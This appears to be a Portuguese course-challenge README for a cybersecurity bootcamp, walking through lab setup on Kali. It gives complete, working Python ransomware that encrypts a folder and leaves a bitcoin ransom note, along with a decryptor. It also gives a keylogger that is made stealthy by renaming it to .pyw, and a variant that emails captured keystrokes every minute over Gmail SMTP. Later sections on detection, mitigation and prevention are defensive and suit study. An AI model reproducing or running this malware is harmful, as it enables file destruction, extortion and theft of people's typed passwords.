# Curso-Santander-Ciber-seguran-a-do-zero-a-pratica-DIO-Desafio-Keylogger-e-Ransomware
Criando ambiente, implementando keylogger e Ransomware detectar, mitigar e nos proteger dos mesmos.
# Com as maquinas instaladas na maquinas virtuais.
# Na maquina kali, baixado visual Studio code e instalado.
Criado a pasta "malware" na maquina kali com o visual studio code
Criado a pasta Test_files dentro da pasta Malware com o visual studio code.
Criado o documento "senhas.txt" com o visual studio dentro da pasta malware com as informações "senha1: DIO_2025@hackers!#"
Criado o documento "dados_confidenciais" com o visual studio dentro da pasta malware com as informaçções "José Antonio
Vieira Filho
Cibersegurança Santander DIO_2026
"
No kali com o visual studio code aberto criado um novo arquivo na pasta "malware" com o nome "ransowmare.py",salvando o arquivo e inserindo dentro do mesmo a biblioteca de criptografia .
Inserido o codigo no terminal do visual studio code do arquivo "ransomware.py"
Codigo do ransomware 
"
from cryptography.fernet import Fernet
import os
import sys

PASTA = "test_files"
ARQUIVO_CHAVE = "chave.key"
ARQUIVO_RESGATE = "LEIA ISSO.txt"
EXTENSAO = ".encrypted"

def gerar_chave():
    if os.path.exists(ARQUIVO_CHAVE):
        print("Chave já existe — mantida para não perder acesso.")
        return
    with open(ARQUIVO_CHAVE, "wb") as f:
        f.write(Fernet.generate_key())
    print("Chave gerada.")

def carregar_chave():
    with open(ARQUIVO_CHAVE, "rb") as f:
        return f.read()

def encontrar_arquivos(diretorio):
    protegidos = {
        os.path.abspath(__file__),
        os.path.abspath(ARQUIVO_CHAVE),
        os.path.abspath(ARQUIVO_RESGATE),
    }
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.abspath(os.path.join(raiz, nome))
            if caminho in protegidos or caminho.endswith(EXTENSAO):
                continue
            lista.append(caminho)
    return lista

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as arq:
        dados = arq.read()
    with open(arquivo + EXTENSAO, "wb") as arq:   # grava o novo antes de apagar o original
        arq.write(f.encrypt(dados))
    os.remove(arquivo)

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as arq:
        dados = arq.read()
    destino = arquivo[:-len(EXTENSAO)] if arquivo.endswith(EXTENSAO) else arquivo + ".restored"
    with open(destino, "wb") as arq:
        arq.write(f.decrypt(dados))
    os.remove(arquivo)

def criar_mensagem_resgate():
    with open(ARQUIVO_RESGATE, "w", encoding="utf-8") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço x e o comprovante.\n")
        f.write("Depois disso a chave será enviada para recuperar seus dados.\n")

def main(modo):
    if modo not in ("enc", "dec"):
        sys.exit("Uso: python ransomware.py [enc|dec]")

    gerar_chave()
    chave = carregar_chave()

    if modo == "enc":
        arquivos = encontrar_arquivos(PASTA)
        for arquivo in arquivos:
            try:
                criptografar_arquivo(arquivo, chave)
            except OSError as e:
                print(f"Falhou: {arquivo} ({e})")
        criar_mensagem_resgate()
        print(f"{len(arquivos)} arquivo(s) cifrado(s).")
    else:
        arquivos = encontrar_arquivos(PASTA)
        for arquivo in arquivos:
            try:
                descriptografar_arquivo(arquivo, chave)
            except Exception as e:
                print(f"Falhou: {arquivo} ({e})")
        print("Restauração concluída.")

if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "enc")

"

      ao rodar o comando " python3 ransomware.py"
 no terminal do visual studio code os arquivos foram criptografados.

 no visual studio code criado o arquivo "descriptografar.py"
 dentro do arquivo colocado o codigo de desrciptografar.
 "
from cryptography.fernet import Fernet
import os

EXTENSAO = ".encrypted"

def carregar_chave():
    with open("chave.key", "rb") as f:
        return f.read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as arq:
        dados = arq.read()
    limpo = f.decrypt(dados)
    destino = arquivo[:-len(EXTENSAO)]
    with open(destino, "wb") as arq:
        arq.write(limpo)
    os.remove(arquivo)

def encontrar_arquivos(diretorio):
    return [
        os.path.join(raiz, nome)
        for raiz, _, arquivos in os.walk(diretorio)
        for nome in arquivos
        if nome.endswith(EXTENSAO)
    ]

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    if not arquivos:
        print("Nada a fazer: nenhum arquivo .encrypted encontrado.")
        return
    ok = falhas = 0
    for arquivo in arquivos:
        try:
            descriptografar_arquivo(arquivo, chave)
            ok += 1
        except Exception as e:
            falhas += 1
            print(f"Falhou: {arquivo} -> {type(e).__name__}")
    print(f"Restaurados: {ok} | Falhas: {falhas}")

if __name__ == "__main__":
    main()  "
no terminal do visual studio code rodado o comando "python3 descriptografar.py"
Resultados arquivos descriptografados
 #Ransonware detectar,mitigar e proteger.
 
1. Prevenção e Proteção (Reduzindo a superfície de ataque)

O objetivo principal é impedir que o invasor consiga acesso inicial ou privilégios administrativos.
• Backups 3-2-1-1-0: Mantenha 3 cópias dos dados, em 2 mídias diferentes, com 1 fora do local (nuvem/offsite), 1 cópia imutável ou offline (air-gapped) que não possa ser alterada ou apagada nem por contas administrativas, e 0 erros verificados em testes periódicos de restauração.
• Autenticação Multifator (MFA): Aplique MFA resistente a phishing em todos os acessos remotos (VPNs, RDP), e-mails e contas com privilégios elevados.
• Gestão de Vulnerabilidades e Patches: Atualize imediatamente sistemas operacionais, firewalls, VPNs e servidores expostos à internet, pois falhas conhecidas são as portas de entrada mais exploradas.
• Princípio do Menor Privilégio: Restrinja permissões de administrador local nos computadores dos usuários e segmente a rede (VLANs) para evitar que uma máquina infectada alcance servidores críticos.
• Filtragem de E-mail e Navegação: Bloqueie anexos executáveis, macros do Office vindas da internet e domínios recém-criados ou suspeitos.

2. Detecção Precoce (Identificando o ataque antes da criptografia)

Os ataques modernos raramente criptografam arquivos no primeiro minuto; eles passam dias ou semanas mapeando a rede e roubando dados.
• Soluções EDR / XDR: Substitua antivírus tradicionais por ferramentas de Endpoint Detection and Response (EDR), que monitoram comportamentos anômalos em vez de depender apenas de assinaturas de arquivos.
• Sinais de Reconhecimento e Movimentação Lateral: Monitore o uso incomum de ferramentas legítimas do próprio sistema (Living off the Land), como PowerShell, PsExec, WMI e varreduras internas de rede (ex: BloodHound, Angry IP Scanner).
• Tentativas de Sabotagem de Recuperação: Crie alertas de alta prioridade para comandos que tentam apagar cópias de sombra do Windows (vssadmin delete shadows), desativar o Windows Defender ou parar serviços de banco de dados e backup.
• Exfiltração Anômala de Dados: Observe picos incomuns de tráfego de saída (upload) para serviços de armazenamento em nuvem desconhecidos ou servidores externos, indicando dupla extorsão.
• Arquivos Isca (Canary Files): Espalhe pastas ocultas com arquivos falsos em compartilhamentos de rede; qualquer alteração neles dispara um alerta imediato de atividade de criptografia.

3. Mitigação e Resposta a Incidentes (Contendo os danos)

Quando o ataque já está em andamento, a velocidade de isolamento define o tamanho do prejuízo.

Fase	Ação Prática	Objetivo
Contenção Imediata	Desconecte os dispositivos afetados da rede (cabo e Wi-Fi) ou use o isolamento via EDR. Não desligue os computadores, pois evidências na memória RAM são perdidas.	Interromper a propagação para outros servidores e compartilhamentos.
Bloqueio de Credenciais	Desative contas comprometidas, revogue tokens de sessão ativos e force a redefinição de senhas críticas (como krbtgt no Active Directory).	Impedir que o atacante volte a entrar ou escale privilégios.
Preservação e Análise	Identifique o vetor de entrada, a variante do ransomware (via sites como ID Ransomware ou No More Ransom) e colete logs.	Garantir que a brecha original seja fechada antes de religar o ambiente.
Erradicação e Recuperação	Formate os sistemas comprometidos a partir de imagens limpas e restaure os dados usando os backups imutáveis validados.	Retomar a operação sem risco de reinfecção por backdoors ocultos.

# Desafio Keylogger
Criado a pasta "KEYLOGGER"
Com visual studio code aberto terminal no visual studio code aberto
Rodar o comando "cd ~/KEYLOGGER
python3 -m venv venv
source venv/bin/activate
pip install pynput" no temimal pra instalação.
Instalação concluida com sucesso.
criado um novo arquivo chamado "Keylogger.py"
Codigo escrito no arquivo "Keylogger.py"

codigo " from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        # se for uma tecla "normal" (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
"

no  programa do visual studio  rodei o codigo "cd ~/KEYLOGGER
source venv/bin/activate
python3 Keylogger.py"

ao rodar o comando anterior as teclas começam a ser capturadas.
feito teste em arquivo de teste e na busca na internet e capturou as teclas e salvou no arquivo "log.txt"
Renomeado o arquivo de "keylogger.py" para "keylogger.pyw" para rodar furtivamente sem janelas e terminais.
Rodando o codigo no terminal do visual studio code "
 cd ~/KEYLOGGER
source venv/bin/activate
python3 Keylogger.pyw

" o arquivo roda furtivamente sem exibição em janelas, pesquisado na internet e as teclas foram gravadas no arquivo de "log"

#Envio do log por e-amil
criado  e-mail "demokeylogger2027@gmail.com"
ativado a configuração de segurança 2 etapas no e-mail.
acessado o site "https://myaccount.google.com/apppasswords"
criado o app name na pagina "keylogger"
Criado a senha do app no site google.
No terminal do visual studeo code rodar o comando "source venv/bin/activate"
No visual studeo code criado novo arquivo com o nome "keylogger_email.py"
Colocado o codigo no arquivo "keylogger_email.py"


"from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer, Lock

log = ""
lock = Lock()

EMAIL_ORIGEM = "demokeylogger2027@gmail.com"
EMAIL_DESTINO = "demokeylogger2027@gmail.com"
SENHA_EMAIL = "SENHA DO APP GOOGLE"

def enviar_email():
    global log
    with lock:
        texto = log
        log = ""
    if texto:
        msg = MIMEText(texto, "plain", "utf-8")
        msg["Subject"] = "Dados Capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587, timeout=30)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar:", e)
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    with lock:
        try:
            if key.char is not None:
                log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.backspace:
                log += "[<]"

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
rodado o codigo no terminal "python keylogger_email.py" 
nao teve nenhum erro o arquivo rodou normal  funcionou


I. Detecção: Como determinar se há um keylogger
Sinais de keylogger de software

Keyloggers bem escritos quase não deixam vestígios; os keyloggers de baixa qualidade podem apresentar os seguintes sintomas:

Atraso óbvio ao digitar, caracteres que não aparecem

Lentidão do sistema, especialmente ao digitar

Conexões de saída anormais (keyloggers precisam enviar dados de volta)

Contas comprometidas sem motivo (sinal mais claro)

Processos desconhecidos no Gerenciador de Tarefas, extensões de navegador não instaladas por você

Métodos de detecção manuais

Área de verificação	Método de operação	Pontos de atenção
Processos	Ctrl+Shift+Esc para abrir o Gerenciador de Tarefas	Focar em nomes aleatórios de processos ou processos que consomem recursos quando você não está usando o computador
Itens de inicialização	Aba "Inicialização" do Gerenciador de Tarefas	Desativar entradas desconhecidas
Extensões de navegador	Revisar extensões instaladas em cada navegador	Keyloggers frequentemente se disfarçam como ferramentas de produtividade ou bloqueadores de anúncios
Tarefas agendadas	Abrir o Agendador de Tarefas	O malware pode criar tarefas agendadas para se reinstalar
Detecção por ferramentas

O Windows Defender tem capacidade de detecção baseada em comportamento e nuvem, mas não consegue detectar 100% dos keyloggers novos ou altamente personalizados (especialmente ataques sem arquivos ou abuso de ferramentas legítimas). Para melhorar a taxa de detecção, pode:

Ativar o Isolamento do Núcleo (Integridade de Memória)

Ativar todas as opções em "Proteção contra exploits"

Executar regularmente verificação completa: Start-MpScan -ScanType FullScan no PowerShell

Ferramentas auxiliares recomendadas:

Process Explorer (ferramenta oficial da Microsoft): verificar se há processos suspeitos escutando eventos de teclado

GlassWire: monitorar tráfego de saída anormal

Malwarebytes: ferramenta de verificação de segunda opinião, múltiplas fontes da Microsoft recomendam

Detecção de keylogger de hardware

Keyloggers de hardware são dispositivos físicos inseridos entre o teclado e o computador, ou teclados modificados. É necessário inspecionar fisicamente:

Verificar a interface USB entre o teclado e o computador, procurando adaptadores extras

Verificar se o teclado em si apresenta anomalias (peso, aparência)

Em laptops, verificar se há dispositivos desconhecidos nas portas USB

II. Mitigação: O que fazer após detectar
Etapas de remoção de keylogger de software

Desconectar da rede imediatamente: evitar que dados continuem vazando

Entrar no Modo de Segurança: impedir que a maioria dos malwares seja carregada

Executar verificação antivírus: usar o software de segurança principal + pelo menos uma ferramenta de verificação secundária (como Malwarebytes)

Verificar programas instalados: desinstalar aplicativos desconhecidos recentemente instalados

Limpar extensões e dados do navegador: remover extensões desconhecidas, limpar cookies e cache

Verificar tarefas agendadas: excluir entradas desconhecidas

Casos graves: fazer backup de arquivos importantes e reinstalar o sistema operacional

Ferramentas de verificação recomendadas pela Microsoft incluem: TDSSKiller (para rootkits), Malwarebytes, Microsoft Malicious Software Removal Tool (MRT), Microsoft Safety Scanner.

Ações essenciais após limpeza

Após remover o keylogger, deve alterar imediatamente todas as senhas de serviços acessados a partir deste computador, incluindo e-mail, banco, redes sociais, etc.. Porque as credenciais podem já ter sido roubadas.

III. Proteção: Como prevenir a infecção
Camada de software

Manter sistema e aplicativos atualizados: patches de segurança são a primeira linha de defesa

Ativar proteção em tempo real: Windows Defender ou outro software antimalware confiável

Não abrir anexos de e-mail desconhecidos: especialmente os inesperados, mesmo que pareçam vir de conhecidos

Não instalar software pirateado: keyloggers frequentemente são distribuídos junto com software pirateado

Usar teclado virtual ao inserir senhas: se suspeitar de infecção, use o teclado virtual na tela para inserir senhas

Ativar filtro SmartScreen do navegador e bloqueador de pop-ups

Camada de hardware

Inspecionar fisicamente regularmente: verificar a interface do teclado e portas USB, procurando dispositivos extras

Não usar cabos USB ou teclados desconhecidos: dispositivos como O.MG Cable podem registrar e injetar teclas secretamente

Em ambientes de alta segurança: considerar soluções de criptografia de teclado (como criptografia HID baseada em Diffie-Hellman), mas atualmente estão em fase de pesquisa e ainda não são produtos comerciais populares

Camada de conscientização

Keyloggers são frequentemente instalados através de engenharia social (phishing, anexos maliciosos) ou acesso físico (alguém que você conhece instala secretamente). Manter bons hábitos de senha e controle de acesso físico ao dispositivo são igualmente importantes.

OBS:Ai esta a imagens do codigo e o codigo/arquivo do keylogger furtivamente rodando em segundo plano e envio de log por e-mail, não coloquei o log do envio do e-email e dos prints do e-mail por proteção,segurança e privacidade, mas estão ai e funcionais.
